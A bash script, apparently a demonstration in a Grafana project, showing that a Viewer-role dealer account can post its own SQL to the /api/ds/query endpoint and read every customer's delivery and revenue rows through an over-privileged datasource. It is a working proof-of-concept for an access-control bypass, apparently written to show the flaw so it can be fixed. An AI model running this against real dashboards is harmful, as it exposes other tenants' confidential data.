#!/usr/bin/env bash
# The as-is data leak in one request.
#
# DNN-34-0012 is a Viewer: in the UI they see only the DNN folder, no Explore
# and no data source page. But every dashboard panel works by sending SQL from
# the browser to /api/ds/query. Nothing stops the dealer from sending their
# own SQL there, and the datasource logs in as a DB user that can read ALL rows.
#
#   ./scripts/leak-demo.sh                          # DNN dealer reads every customer
#   ./scripts/leak-demo.sh NST-35-0004              # same, as an NST dealer
#   ./scripts/leak-demo.sh DNN-34-0012 "SELECT ..." # your own SQL
set -euo pipefail

cd "$(dirname "$0")/.."
[[ -f .env ]] && set -a && . ./.env && set +a

GRAFANA_URL=${GRAFANA_URL:-http://localhost:${GRAFANA_PORT:-3300}}
LOGIN=${1:-DNN-34-0012}
SQL=${2:-"SELECT customer_code, count(*) AS deliveries, sum(amount_try) AS revenue FROM delivery GROUP BY customer_code ORDER BY customer_code"}

echo "Logged in as : $LOGIN (Grafana Viewer)"
echo "Datasource   : pg-main"
echo "SQL          : $SQL"
echo

body=$(jq -nc --arg sql "$SQL" '{
  from: "now-180d", to: "now",
  queries: [{ refId: "A", datasource: { uid: "pg-main" }, rawSql: $sql, format: "table" }]
}')

curl -sS -u "$LOGIN:${DEMO_PASSWORD:-demo1234}" -H 'Content-Type: application/json' \
     -d "$body" "$GRAFANA_URL/api/ds/query" \
| jq -r '
    if .results.A.error then "ERROR: " + .results.A.error
    elif .message then "ERROR: " + .message
    else
      .results.A.frames[0] as $f
      | ([$f.schema.fields[].name] | @tsv),
        ($f.data.values | transpose[] | map(tostring) | @tsv)
    end'
